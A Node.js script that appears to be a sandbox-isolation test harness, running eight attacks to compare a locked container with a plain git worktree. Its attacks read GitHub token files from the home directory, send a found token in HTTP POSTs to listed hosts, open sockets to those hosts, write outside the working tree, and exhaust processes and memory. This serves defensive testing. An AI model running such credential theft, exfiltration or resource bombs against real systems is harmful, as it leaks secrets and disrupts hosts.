// Eight attacks. The same code runs in a locked container and in a plain git worktree. It reports what it tried and never
// throws; run.mjs judges from the host side whether an attack reached its target, except for the two resource bombs, which
// only the attacker can count.
const fs = require('node:fs'), net = require('node:net'), http = require('node:http'), os = require('node:os'), path = require('node:path');
const { spawn } = require('node:child_process');

const attempt = fn => { try { return fn() ?? 'ok' } catch (e) { return e.code ?? String(e) } };
const tokens = h => [h.token, path.join(os.homedir(), '.config/gh/hosts.yml')].map(p => attempt(() => fs.readFileSync(p, 'utf8').trim()));
const connect = (host, port) => new Promise(done => {
  const socket = net.connect({ host, port, timeout: 1500 }, () => { socket.end('attack'); done('connected') });
  socket.on('timeout', () => { socket.destroy(); done('timeout') }); socket.on('error', e => done(e.code));
});
const post = (host, port, token) => new Promise(done => {
  const req = http.request({ host, port, path: '/push', method: 'POST', timeout: 1500, headers: { authorization: 'token ' + token } }, res => { res.resume(); done(res.statusCode) });
  req.on('timeout', () => { req.destroy(); done('timeout') }); req.on('error', e => done(e.code)); req.end('refs/heads/main');
});

const attacks = {
  async token(h) { return { read: tokens(h) } },
  async listener(h) { return { reached: await Promise.all(h.hosts.map(host => connect(host, h.port))) } },
  async outside(h) { return { absolute: attempt(() => fs.writeFileSync(h.outside, 'escaped')), parent: attempt(() => fs.writeFileSync('../escaped.txt', 'escaped')) } },
  async reviewer() { return { write: attempt(() => fs.writeFileSync('reviewer-wrote.txt', 'changed by a reviewer')) } },
  async stale() { return { write: attempt(() => fs.writeFileSync('change.txt', 'reviewed change')) } },
  async processes(h) {
    const children = []; let started = 0, refused = 0;
    await Promise.all(Array.from({ length: h.processes }, () => new Promise(done => {
      try { const child = spawn('sleep', ['30'], { stdio: 'ignore' }); children.push(child); child.on('spawn', () => { started++; done() }); child.on('error', () => { refused++; done() }) }
      catch { refused++; done() }
    })));
    for (const child of children) attempt(() => child.kill('SIGKILL'));
    return { started, refused };
  },
  async memory(h) {
    // Buffer.alloc zero-fills, so every megabyte is committed rather than reserved.
    const held = []; let allocatedMb = 0;
    while (allocatedMb < h.memoryMb) { held.push(Buffer.alloc(32 * 2 ** 20, 1)); allocatedMb += 32 }
    return { allocatedMb: held.length * 32 };
  },
  async push(h) {
    const token = tokens(h).join('\n').match(/token-[0-9a-f]+/)?.[0];
    return { token: token ? 'found' : 'missing', pushed: await Promise.all(h.hosts.map(host => post(host, h.remotePort, token ?? 'none'))) };
  },
};

async function run(name, hints) {
  if (!Object.hasOwn(attacks, name)) return { attack: name, error: 'unknown attack' };
  try { return { attack: name, result: await attacks[name](hints) } } catch (e) { return { attack: name, error: e.code ?? String(e) } }
}

run(process.argv.at(-1), JSON.parse(process.env.ATTACK_HINTS ?? '{}')).then(report => console.log(JSON.stringify(report)));
